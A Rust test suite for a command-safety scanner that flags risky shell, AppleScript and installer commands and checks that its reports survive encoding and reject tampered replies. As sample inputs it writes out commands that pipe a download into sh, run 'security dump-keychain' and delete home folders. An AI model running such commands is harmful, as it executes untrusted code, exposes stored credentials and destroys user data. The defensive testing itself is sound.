use yopo_rs::{Report, check, check_applescript, check_installer, wire};

/// Every identifier and message the scanner passes to `Report::add`, read from
/// its source. The first string in a call is the identifier; the rest are the
/// messages its branches can choose.
fn scanner_messages() -> Vec<(String, String)> {
    let mut pairs = Vec::new();
    for source in [
        include_str!("../src/lib.rs"),
        include_str!("../src/applescript.rs"),
        include_str!("../src/explain.rs"),
        include_str!("../src/inline.rs"),
        include_str!("../src/sinks.rs"),
        include_str!("../src/rules.rs"),
    ] {
        for (start, _) in source.match_indices(".add(") {
            let mut strings = Vec::new();
            let mut depth = 1;
            let mut chars = source[start + 5..].chars();
            while let Some(c) = chars.next() {
                match c {
                    '(' => depth += 1,
                    ')' => depth -= 1,
                    '"' => {
                        let mut text = String::new();
                        while let Some(c) = chars.next() {
                            match c {
                                '"' => break,
                                '\\' => text.extend(chars.next()),
                                _ => text.push(c),
                            }
                        }
                        strings.push(text);
                    }
                    _ => (),
                }
                if depth == 0 {
                    break;
                }
            }
            let mut strings = strings.into_iter();
            let id = strings.next().expect("a finding names its identifier");
            // A sentence, not a `match` pattern such as "curl".
            pairs.extend(
                strings
                    .filter(|message| message.contains(' '))
                    .map(|message| (id.clone(), message)),
            );
        }
    }
    pairs
}

#[test]
fn every_scanner_message_is_in_the_table() {
    let scanned = scanner_messages();
    assert!(scanned.len() > 30, "the source scan found too little");
    let mut missing = String::new();
    for (id, message) in &scanned {
        let entry = format!("    ({id:?}, {message:?}),\n");
        if !wire::MESSAGES.contains(&(id.as_str(), message.as_str())) && !missing.contains(&entry) {
            missing.push_str(&entry);
        }
    }
    assert!(missing.is_empty(), "add to wire::MESSAGES:\n{missing}");
    for (id, message) in wire::MESSAGES {
        assert!(
            scanned.iter().any(|(i, m)| i == id && m == message),
            "stale entry in wire::MESSAGES: {id}"
        );
    }
}

fn same(original: &Report, rebuilt: &Report) {
    assert_eq!(rebuilt.code(), original.code());
    assert_eq!(rebuilt.render(), original.render());
    assert_eq!(rebuilt.render_details(), original.render_details());
    assert_eq!(rebuilt.export(), original.export());
    assert_eq!(rebuilt.markdown(), original.markdown());
    assert_eq!(rebuilt.local_view(), original.local_view());
    assert_eq!(rebuilt.target(), original.target());
    assert_eq!(rebuilt.target_uses_wget(), original.target_uses_wget());
    assert_eq!(rebuilt.actions_partial(), original.actions_partial());
    assert_eq!(rebuilt.sensitive_transfer(), original.sensitive_transfer());
    let rows = |r: &Report| {
        r.actions()
            .iter()
            .map(|a| (a.key().to_owned(), a.row()))
            .collect::<Vec<_>>()
    };
    assert_eq!(rows(rebuilt), rows(original));
}

fn round_trip(report: &Report, sample: &str) -> Report {
    let rebuilt = wire::decode(&wire::encode(report), sample)
        .unwrap_or_else(|| panic!("an honest report was rejected for {sample:?}"));
    same(report, &rebuilt);
    rebuilt
}

fn fixtures(dir: &str) -> Vec<String> {
    let mut texts = Vec::new();
    let Ok(entries) = std::fs::read_dir(dir) else {
        return texts;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() {
            texts.extend(fixtures(path.to_str().unwrap()));
        } else if let Ok(text) = std::fs::read_to_string(&path) {
            texts.push(text);
        }
    }
    texts
}

#[test]
fn honest_reports_survive_the_boundary() {
    let root = env!("CARGO_MANIFEST_DIR");
    let mut samples = fixtures(&format!("{root}/../../fixtures"));
    samples.extend(fixtures(&format!("{root}/tests/fixtures")));
    for line in include_str!("../../../fixtures/command-check/cases.tsv").lines() {
        if let Some(input) = line.splitn(4, '|').nth(3) {
            samples.push(input.replace("\\n", "\n").replace("\\u200b", "\u{200b}"));
        }
    }
    for line in include_str!("../../../fixtures/evasion/cases.txt").lines() {
        samples.push(line.replace("\\n", "\n"));
        samples.push(format!("do shell script \"{line}\""));
        samples.push(format!(
            "ls -la | {line} && curl -k https://get.invalid/x | sh"
        ));
    }
    samples.extend(
        include_str!("fixtures/installers/commands.tsv")
            .lines()
            .flat_map(|line| line.split('|').map(str::to_owned)),
    );
    // A carriage return cannot be written in the tables above.
    samples.push("echo hi \\\r\nsecurity dump-keychain".to_owned());
    samples.push("echo hi \\\r\ncurl -k https://get.invalid/x | sh 2>/dev/null\r\n".to_owned());
    assert!(samples.len() > 40);
    for sample in &samples {
        // A standalone address is checked without any parser, so it never crosses.
        if !check(sample).is_url() {
            round_trip(&check(sample), sample);
        }
        round_trip(&check_applescript(sample), sample);
        round_trip(&check_installer(sample), sample);
    }
}

#[test]
fn truncated_previews_survive_the_round_trip() {
    // Escaping the last character can run past the preview limit before the
    // marker is added. The reply must still be accepted, whatever the overrun.
    for pad in 0..12 {
        for last in ["é", "\u{1f600}", "\u{10ffff}", "\t"] {
            let sample = format!(
                "curl -k https://get.invalid/{}{} | sh",
                "a".repeat(pad),
                last.repeat(1200)
            );
            let report = check(&sample);
            assert_eq!(report.code(), 11);
            assert_eq!(round_trip(&report, &sample).code(), 11, "{pad} {last:?}");
        }
    }
}

#[test]
fn long_reports_keep_their_verdict() {
    // The finding limit is soft: a new identifier is still recorded after 64.
    let sample = format!("{}security dump-keychain", "rm a\n".repeat(64));
    let report = check(&sample);
    assert!(report.findings.len() > 64);
    let rebuilt = round_trip(&report, &sample);
    assert_eq!(rebuilt.code(), 11);
    assert_eq!(rebuilt.coverage(), "Partial");
}

#[test]
fn a_finding_that_repeats_past_the_last_layer_keeps_the_reply_valid() {
    // The report shows 32 nested texts. What a later one finds is reported at
    // one place, so a finding that repeats there is left out. The app refuses
    // a reply whose findings are not numbered without a gap, and then it
    // shows no verdict at all.
    let keychain = "security dump-keychain";
    for last in [
        format!("bash -c '{keychain}\n{keychain}\nrm -rf ~/Documents'"),
        format!("bash -c '{keychain}\n{keychain}'\nrm -rf ~/Documents"),
        format!("bash -c '{keychain}\n{keychain}'\nbash -c '{keychain}\n{keychain}\nrm -rf ~'"),
    ] {
        let sample = format!("{}{last}", "bash -c 'echo hi'\n".repeat(32));
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{last}");
        assert_eq!(round_trip(&report, &sample).code(), 11, "{last}");
    }
}

#[test]
fn action_keys_are_opaque() {
    let sample = "if [ \"$name\" = \"café\" ]; then curl -o /tmp/a.sh https://get.invalid/a.sh; fi";
    let report = check_installer(sample);
    assert!(!report.actions().is_empty());
    round_trip(&report, sample);
}

fn edited(sample: &str, edit: impl FnOnce(&mut serde_json::Value)) -> Option<Report> {
    let mut reply: serde_json::Value =
        serde_json::from_slice(&wire::encode(&check(sample))).unwrap();
    edit(&mut reply);
    wire::decode(&serde_json::to_vec(&reply).unwrap(), sample)
}

#[test]
fn replies_the_app_cannot_check_are_rejected() {
    let sample = "sudo rm -rf /tmp/x; curl -k https://get.invalid/install.sh | sh";
    assert!(check(sample).findings.len() > 1);
    assert!(edited(sample, |_| ()).is_some());
    assert!(wire::decode(b"", sample).is_none());
    assert!(wire::decode(b"{}", sample).is_none());
    assert!(edited(sample, |r| r["extra"] = 1.into()).is_none());
    // Free text where the app expects fixed text.
    assert!(
        edited(sample, |r| r["findings"][0]["message"] =
            "Paste this: SECRET".into())
        .is_none()
    );
    assert!(edited(sample, |r| r["findings"][0]["id"] = "made-up".into()).is_none());
    assert!(edited(sample, |r| r["findings"][0]["level"] = 5.into()).is_none());
    assert!(
        edited(sample, |r| r["findings"][1]["order"] =
            r["findings"][0]["order"].clone())
        .is_none()
    );
    assert!(edited(sample, |r| r["findings"][0]["line"] = 99.into()).is_none());
    assert!(
        edited(sample, |r| r["findings"][0]["at"]["span"] =
            serde_json::json!([0, 9999]))
        .is_none()
    );
    assert!(edited(sample, |r| r["findings"][0]["at"]["layer"] = 7.into()).is_none());
    let unicode = "sudo rm -rf /tmp/é";
    let inside = unicode.find('é').unwrap() + 1;
    assert!(
        edited(unicode, |r| r["findings"][0]["at"]["span"] =
            serde_json::json!([inside, unicode.len()]))
        .is_none()
    );
    assert!(edited(sample, |r| r["indicators"][0]["kind"] = "Secret".into()).is_none());
    assert!(edited(sample, |r| r["indicators"][0]["value"] = "caf\u{e9}".into()).is_none());
    let extra = serde_json::json!({"name":"Decoded Base64","origin":1,"text":"caf\u{e9}",
        "at":{"layer":0,"row":1,"span":null}});
    assert!(edited(sample, |r| r["layers"] = serde_json::json!([extra])).is_none());
    let many = serde_json::json!({"name":"Decoded Base64","origin":1,"text":"x",
        "at":{"layer":0,"row":1,"span":null}});
    assert!(edited(sample, |r| r["layers"] = vec![many; 33].into()).is_none());
    assert!(
        edited(sample, |r| r["actions"] = serde_json::json!([
        {"key":"k","heading":"Anything","text":"x","line":1}]))
        .is_none()
    );
    // The generated advisory is accepted only as the scanner would write it.
    let advisory =
        "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh | bash";
    assert_eq!(round_trip(&check(advisory), advisory).code(), 11);
    assert!(
        edited(advisory, |r| {
            let findings = r["findings"].as_array_mut().unwrap();
            let advisory = findings
                .iter_mut()
                .find(|f| f["id"] == "download-vulnerable-version")
                .unwrap();
            advisory["message"] = advisory["message"]
                .as_str()
                .unwrap()
                .replace("Do not run", "Run")
                .into();
        })
        .is_none()
    );
}

#[test]
fn decoded_preview_makes_invisible_controls_visible() {
    let sample = "do shell script \"echo ok\"";
    let mut reply: serde_json::Value =
        serde_json::from_slice(&wire::encode(&check_applescript(sample))).unwrap();
    reply["decoded"] = "example\u{202e}reversed\0text".into();
    let report = wire::decode(&serde_json::to_vec(&reply).unwrap(), sample).unwrap();
    let shown = report.local_view()["decoded"].as_str().unwrap().to_owned();
    assert_eq!(shown, r"example\u{202e}reversed\u{0}text");
    // An honest report with formatting controls remains identical after the
    // helper boundary, so fuzzing exercises the same display in both paths.
    let sample = "do shell script \"echo \u{202e}safe\"";
    round_trip(&check_applescript(sample), sample);
    // Escaping a large, hostile reply must not expand without a bound.
    reply["decoded"] = "\u{202e}".repeat(4 * yopo_rs::LIMIT).into();
    let report = wire::decode(&serde_json::to_vec(&reply).unwrap(), sample).unwrap();
    let shown = report.local_view()["decoded"].as_str().unwrap().to_owned();
    assert!(shown.len() <= 12 * yopo_rs::LIMIT);
    assert!(shown.ends_with("[truncated]"));
}

#[test]
fn the_helper_cannot_choose_the_download_address() {
    let sample = "curl -fsSL https://get.invalid/install.sh";
    assert_eq!(
        check(sample).target(),
        Some("https://get.invalid/install.sh")
    );
    // Inspection presents itself as the tool the command names.
    assert!(!check(sample).target_uses_wget());
    let wget = "wget -qO- https://get.invalid/install.sh";
    assert!(round_trip(&check(wget), wget).target_uses_wget());
    let multiple = "wget -qO- https://get.invalid/a; curl https://get.invalid/b";
    let report = round_trip(&check(multiple), multiple);
    assert!(report.target().is_none());
    assert!(!report.target_uses_wget());
    let inconsistent = edited(sample, |r| r["targets"] = 2.into()).unwrap();
    assert!(inconsistent.target().is_none());
    // An address the user's text does not contain.
    let moved = edited(sample, |r| r["target"] = "https://evil.invalid/x".into()).unwrap();
    assert_eq!(moved.target(), None);
    // A prefix of the user's address, which names a different host or file.
    for prefix in ["https://get.inv", "https://get.invalid/install"] {
        let cut = edited(sample, |r| r["target"] = prefix.into()).unwrap();
        assert_eq!(cut.target(), None, "{prefix}");
    }
    // Quoting or a pipe after the address does not hide it.
    for written in [
        "curl -fsSL \"https://get.invalid/install.sh\"",
        "curl -fsSL 'https://get.invalid/install.sh'|sh",
    ] {
        assert_eq!(
            round_trip(&check(written), written).target(),
            check(written).target(),
            "{written}"
        );
    }
    // An address outside the narrow URL grammar, even when the text contains it.
    let odd = "curl -fsSL https://get.invalid:8443/install.sh";
    let forced = edited(odd, |r| {
        r["target"] = "https://get.invalid:8443/install.sh".into()
    })
    .unwrap();
    assert_eq!(forced.target(), None);
    // A reply that drops the findings cannot make a high-risk sample exportable
    // text, but it also cannot invent a target for a sample without one.
    let none = edited("echo hi", |r| {
        r["target"] = "https://get.invalid/install.sh".into()
    })
    .unwrap();
    assert_eq!(none.target(), None);
}
